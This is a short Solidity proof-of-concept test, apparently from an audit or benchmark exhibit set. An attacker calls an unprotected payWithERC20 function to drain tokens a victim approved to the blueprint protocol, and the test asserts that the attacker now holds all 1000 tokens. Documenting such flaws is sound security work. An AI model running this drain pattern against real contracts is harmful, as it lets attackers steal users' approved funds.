// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9014_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        address victim = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        // Admin setup: add payment token and set fee (ordinary documented use)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Normal setup: victim approves protocol for fee payment (extra amount)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker exploits unprotected payWithERC20 to drain victim's approved funds
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "drain failed");
    }
}
